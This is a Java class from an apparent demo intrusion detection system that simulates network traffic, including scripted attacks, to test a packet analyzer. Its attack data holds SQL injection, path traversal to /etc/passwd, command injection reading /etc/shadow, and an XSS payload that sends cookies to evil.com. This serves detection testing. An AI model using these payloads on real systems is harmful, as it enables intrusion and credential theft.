package com.ids.service;

import com.ids.detector.PacketAnalyzer;
import com.ids.model.Alert;
import com.ids.model.NetworkPacket;
import com.ids.model.NetworkPacket.Protocol;

import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;

/**
 * Simulates real-time network traffic capture and feeds packets
 * through the PacketAnalyzer engine.
 * 
 * In a production deployment, this would use:
 *  - libpcap/WinPcap via JNI (Pcap4J library)
 *  - Java raw socket capture
 *  - SPAN port / TAP device mirror
 * 
 * For this demo, realistic traffic patterns are generated.
 */
public class TrafficMonitor {

    private final AlertService alertService;
    private final PacketAnalyzer analyzer = new PacketAnalyzer();

    private final ScheduledExecutorService scheduler = Executors.newScheduledThreadPool(2);
    private final Random rng = new Random();

    // ── Live counters ──────────────────────────────────────────────────────
    private final AtomicLong  totalPackets    = new AtomicLong(0);
    private final AtomicLong  totalBytes      = new AtomicLong(0);
    private final AtomicInteger tcpCount      = new AtomicInteger(0);
    private final AtomicInteger udpCount      = new AtomicInteger(0);
    private final AtomicInteger suspiciousCount = new AtomicInteger(0);
    private final AtomicBoolean running       = new AtomicBoolean(false);

    private volatile double packetsPerSecond = 0;
    private volatile int    activeConnections = 0;
    private long lastCountTimestamp = System.currentTimeMillis();
    private long lastCount = 0;

    // ── Attack scenario injection ──────────────────────────────────────────
    private static final String[] ATTACKER_IPS = {
        "185.220.101.45", "193.32.127.10", "45.142.212.100",
        "91.108.4.220",   "198.54.117.44", "103.21.244.99",
        "172.16.200.5",   "185.156.73.11"
    };

    private static final String[] INTERNAL_IPS = {
        "192.168.1.10", "192.168.1.11", "192.168.1.50",
        "10.0.0.5",     "10.0.0.12",    "10.10.1.100"
    };

    private static final String[] SERVER_IPS = {
        "192.168.1.1",  "10.0.0.1",  "10.0.0.2"
    };

    // HTTP payloads for injection simulation
    private static final String[] BENIGN_PAYLOADS = {
        "GET /index.html HTTP/1.1",
        "GET /api/v1/users HTTP/1.1",
        "POST /api/v1/data HTTP/1.1",
        "GET /static/app.js HTTP/1.1",
        "GET /favicon.ico HTTP/1.1"
    };

    private static final String[] ATTACK_PAYLOADS = {
        "GET /login?user=admin' OR '1'='1 HTTP/1.1",
        "POST /search?q=<script>alert(document.cookie)</script> HTTP/1.1",
        "GET /files/../../../../etc/passwd HTTP/1.1",
        "POST /api/exec?cmd=;id;whoami HTTP/1.1",
        "GET /.git/config HTTP/1.1",
        "POST /wp-login.php HTTP/1.1",
        "GET /admin?union+select+1,2,table_name+from+information_schema.tables-- HTTP/1.1",
        "POST /login HTTP/1.1\r\nContent: password=admin&user=root",
        "darkweb.onion C2 beacon"
    };

    public TrafficMonitor(AlertService alertService) {
        this.alertService = alertService;
    }

    public void start() {
        running.set(true);

        // Packet generation: 20-40 packets per second (normal bursts)
        scheduler.scheduleAtFixedRate(this::generatePacketBurst, 0, 100, TimeUnit.MILLISECONDS);

        // Inject periodic attack scenarios every 5-15 seconds
        scheduler.scheduleAtFixedRate(this::injectAttackScenario, 3, 8, TimeUnit.SECONDS);

        // Update PPS counter every second
        scheduler.scheduleAtFixedRate(this::updateStats, 1, 1, TimeUnit.SECONDS);

        System.out.println("[✓] Traffic monitor started (simulation mode)");
    }

    public void stop() {
        running.set(false);
        scheduler.shutdownNow();
    }

    // ── Packet Generation ──────────────────────────────────────────────────

    private void generatePacketBurst() {
        if (!running.get()) return;
        int burst = 3 + rng.nextInt(5);
        for (int i = 0; i < burst; i++) {
            NetworkPacket pkt = generateNormalPacket();
            processPacket(pkt);
        }
    }

    private NetworkPacket generateNormalPacket() {
        NetworkPacket pkt = new NetworkPacket();
        boolean inbound = rng.nextBoolean();

        if (inbound) {
            pkt.setSourceIp(randomIp());
            pkt.setDestIp(SERVER_IPS[rng.nextInt(SERVER_IPS.length)]);
        } else {
            pkt.setSourceIp(INTERNAL_IPS[rng.nextInt(INTERNAL_IPS.length)]);
            pkt.setDestIp(randomIp());
        }

        // Random protocol
        Protocol[] protos = {Protocol.TCP, Protocol.TCP, Protocol.TCP, Protocol.UDP, Protocol.HTTP, Protocol.HTTPS};
        Protocol proto = protos[rng.nextInt(protos.length)];
        pkt.setProtocol(proto);

        pkt.setSourcePort(1024 + rng.nextInt(60000));
        pkt.setDestPort(commonDestPort());
        pkt.setSize(64 + rng.nextInt(1400));
        pkt.setTtl(64 + rng.nextInt(128));
        pkt.setFlags(randomTcpFlag());

        if (proto == Protocol.HTTP || proto == Protocol.TCP && pkt.getDestPort() == 80) {
            pkt.setPayload(BENIGN_PAYLOADS[rng.nextInt(BENIGN_PAYLOADS.length)].getBytes());
        }

        return pkt;
    }

    private void injectAttackScenario() {
        if (!running.get()) return;
        int scenario = rng.nextInt(12);

        switch (scenario) {
            case 0 -> injectPortScan();
            case 1 -> injectSqlInjection();
            case 2 -> injectBruteForce();
            case 3 -> injectDDoS();
            case 4 -> injectXss();
            case 5 -> injectPathTraversal();
            case 6 -> injectSshBrute();
            case 7 -> injectCmdInjection();
            case 8 -> injectDataExfil();
            case 9 -> injectArpSpoof();
            case 10 -> injectMalformedPacket();
            case 11 -> injectRansomwareC2();
        }
    }

    private void injectPortScan() {
        String attacker = ATTACKER_IPS[rng.nextInt(ATTACKER_IPS.length)];
        String target   = SERVER_IPS[rng.nextInt(SERVER_IPS.length)];
        for (int p = 20; p < 40; p++) {
            NetworkPacket pkt = new NetworkPacket();
            pkt.setSourceIp(attacker);
            pkt.setDestIp(target);
            pkt.setSourcePort(55000 + rng.nextInt(1000));
            pkt.setDestPort(p);
            pkt.setProtocol(Protocol.TCP);
            pkt.setFlags("SYN");
            pkt.setSize(40);
            pkt.setTtl(64);
            processPacket(pkt);
        }
    }

    private void injectSqlInjection() {
        NetworkPacket pkt = buildAttackPacket(80, Protocol.HTTP);
        pkt.setPayload(("GET /search?q=admin' UNION SELECT 1,username,password,4 FROM users-- HTTP/1.1\r\n" +
                        "Host: victim.com\r\nUser-Agent: sqlmap/1.7.6").getBytes());
        processPacket(pkt);
    }

    private void injectBruteForce() {
        String attacker = ATTACKER_IPS[rng.nextInt(ATTACKER_IPS.length)];
        for (int i = 0; i < 8; i++) {
            NetworkPacket pkt = new NetworkPacket();
            pkt.setSourceIp(attacker);
            pkt.setDestIp(SERVER_IPS[0]);
            pkt.setSourcePort(40000 + i);
            pkt.setDestPort(80);
            pkt.setProtocol(Protocol.HTTP);
            pkt.setFlags("PSH-ACK");
            pkt.setSize(200);
            pkt.setTtl(128);
            pkt.setPayload(("POST /login HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n" +
                            "username=admin&password=pass" + i).getBytes());
            processPacket(pkt);
        }
    }

    private void injectDDoS() {
        String attacker = ATTACKER_IPS[rng.nextInt(ATTACKER_IPS.length)];
        String target   = SERVER_IPS[rng.nextInt(SERVER_IPS.length)];
        for (int i = 0; i < 1200; i++) {
            NetworkPacket pkt = new NetworkPacket();
            pkt.setSourceIp(attacker);
            pkt.setDestIp(target);
            pkt.setSourcePort(1024 + (i % 60000));
            pkt.setDestPort(80);
            pkt.setProtocol(Protocol.TCP);
            pkt.setFlags("SYN");
            pkt.setSize(40);
            pkt.setTtl(64);
            processPacket(pkt);
        }
    }

    private void injectXss() {
        NetworkPacket pkt = buildAttackPacket(80, Protocol.HTTP);
        pkt.setPayload("GET /comment?text=<script>document.location='http://evil.com/steal?c='+document.cookie</script> HTTP/1.1".getBytes());
        processPacket(pkt);
    }

    private void injectPathTraversal() {
        NetworkPacket pkt = buildAttackPacket(80, Protocol.HTTP);
        pkt.setPayload("GET /download?file=../../../etc/passwd HTTP/1.1\r\nHost: server.local".getBytes());
        processPacket(pkt);
    }

    private void injectSshBrute() {
        String attacker = ATTACKER_IPS[rng.nextInt(ATTACKER_IPS.length)];
        for (int i = 0; i < 6; i++) {
            NetworkPacket pkt = new NetworkPacket();
            pkt.setSourceIp(attacker);
            pkt.setDestIp(SERVER_IPS[0]);
            pkt.setSourcePort(55000 + i);
            pkt.setDestPort(22);
            pkt.setProtocol(Protocol.TCP);
            pkt.setFlags("PSH-ACK");
            pkt.setSize(200);
            pkt.setTtl(64);
            pkt.setPayload(("SSH-2.0-libssh2_1.8.0\r\nSSH AUTH attempt " + i).getBytes());
            processPacket(pkt);
        }
    }

    private void injectCmdInjection() {
        NetworkPacket pkt = buildAttackPacket(8080, Protocol.HTTP);
        pkt.setPayload("POST /api/ping?host=8.8.8.8;cat /etc/shadow;id HTTP/1.1\r\nHost: internal.server".getBytes());
        processPacket(pkt);
    }

    private void injectDataExfil() {
        NetworkPacket pkt = new NetworkPacket();
        pkt.setSourceIp(INTERNAL_IPS[0]);
        pkt.setDestIp("104.21.77.89"); // external
        pkt.setSourcePort(51234);
        pkt.setDestPort(4444);
        pkt.setProtocol(Protocol.TCP);
        pkt.setFlags("PSH-ACK");
        pkt.setSize(65000);
        pkt.setTtl(128);
        pkt.setPayload(("EXFIL_DATA: confidential_db_dump.sql").getBytes());
        processPacket(pkt);
    }

    private void injectArpSpoof() {
        NetworkPacket pkt = new NetworkPacket();
        pkt.setSourceIp(INTERNAL_IPS[1]);
        pkt.setDestIp("255.255.255.255");
        pkt.setSourcePort(0);
        pkt.setDestPort(0);
        pkt.setProtocol(Protocol.ARP);
        pkt.setFlags("REPLY");
        pkt.setSize(42);
        pkt.setTtl(1);
        processPacket(pkt);
    }

    private void injectMalformedPacket() {
        NetworkPacket pkt = buildAttackPacket(80, Protocol.TCP);
        pkt.setFlags(rng.nextBoolean() ? "SYN-FIN" : "NULL");
        pkt.setTtl(rng.nextBoolean() ? 0 : 300);
        processPacket(pkt);
    }

    private void injectRansomwareC2() {
        NetworkPacket pkt = buildAttackPacket(31337, Protocol.TCP);
        pkt.setPayload("RANSOM_BEACON: your_files_are_locked payment_btc 0.5 to 1A1zP1eP5".getBytes());
        processPacket(pkt);
    }

    // ── Core Processing ────────────────────────────────────────────────────

    private void processPacket(NetworkPacket pkt) {
        totalPackets.incrementAndGet();
        totalBytes.addAndGet(pkt.getSize());
        if (pkt.getProtocol() == Protocol.TCP)  tcpCount.incrementAndGet();
        if (pkt.getProtocol() == Protocol.UDP)  udpCount.incrementAndGet();
        activeConnections = 10 + rng.nextInt(50);

        List<Alert> alerts = analyzer.analyze(pkt);
        for (Alert alert : alerts) {
            suspiciousCount.incrementAndGet();
            alertService.processAlert(alert);
        }
    }

    // ── Stats ──────────────────────────────────────────────────────────────

    private void updateStats() {
        long now   = System.currentTimeMillis();
        long count = totalPackets.get();
        long elapsed = (now - lastCountTimestamp) / 1000L;
        if (elapsed > 0) {
            packetsPerSecond = (count - lastCount) / (double) elapsed;
            lastCount = count;
            lastCountTimestamp = now;
        }
    }

    public long getTotalPackets()    { return totalPackets.get(); }
    public long getTotalBytes()      { return totalBytes.get(); }
    public int  getTcpCount()        { return tcpCount.get(); }
    public int  getUdpCount()        { return udpCount.get(); }
    public int  getSuspiciousCount() { return suspiciousCount.get(); }
    public double getPacketsPerSec() { return packetsPerSecond; }
    public int  getActiveConnections() { return activeConnections; }

    public String getLiveStatsJson() {
        return String.format(
            "{\"totalPackets\":%d,\"totalBytes\":%d,\"tcpPackets\":%d,\"udpPackets\":%d," +
            "\"suspiciousPackets\":%d,\"pps\":%.1f,\"activeConnections\":%d}",
            totalPackets.get(), totalBytes.get(), tcpCount.get(), udpCount.get(),
            suspiciousCount.get(), packetsPerSecond, activeConnections
        );
    }

    // ── Helpers ────────────────────────────────────────────────────────────

    private NetworkPacket buildAttackPacket(int destPort, Protocol proto) {
        NetworkPacket pkt = new NetworkPacket();
        pkt.setSourceIp(ATTACKER_IPS[rng.nextInt(ATTACKER_IPS.length)]);
        pkt.setDestIp(SERVER_IPS[rng.nextInt(SERVER_IPS.length)]);
        pkt.setSourcePort(40000 + rng.nextInt(20000));
        pkt.setDestPort(destPort);
        pkt.setProtocol(proto);
        pkt.setFlags("PSH-ACK");
        pkt.setSize(500 + rng.nextInt(1000));
        pkt.setTtl(64 + rng.nextInt(64));
        return pkt;
    }

    private String randomIp() {
        return rng.nextInt(223) + "." + rng.nextInt(255) + "." +
               rng.nextInt(255) + "." + (1 + rng.nextInt(254));
    }

    private int commonDestPort() {
        int[] ports = {80, 443, 22, 21, 53, 25, 110, 143, 3306, 8080, 8443, 3389};
        return ports[rng.nextInt(ports.length)];
    }

    private String randomTcpFlag() {
        String[] flags = {"SYN", "SYN-ACK", "ACK", "PSH-ACK", "FIN-ACK", "RST"};
        return flags[rng.nextInt(flags.length)];
    }
}
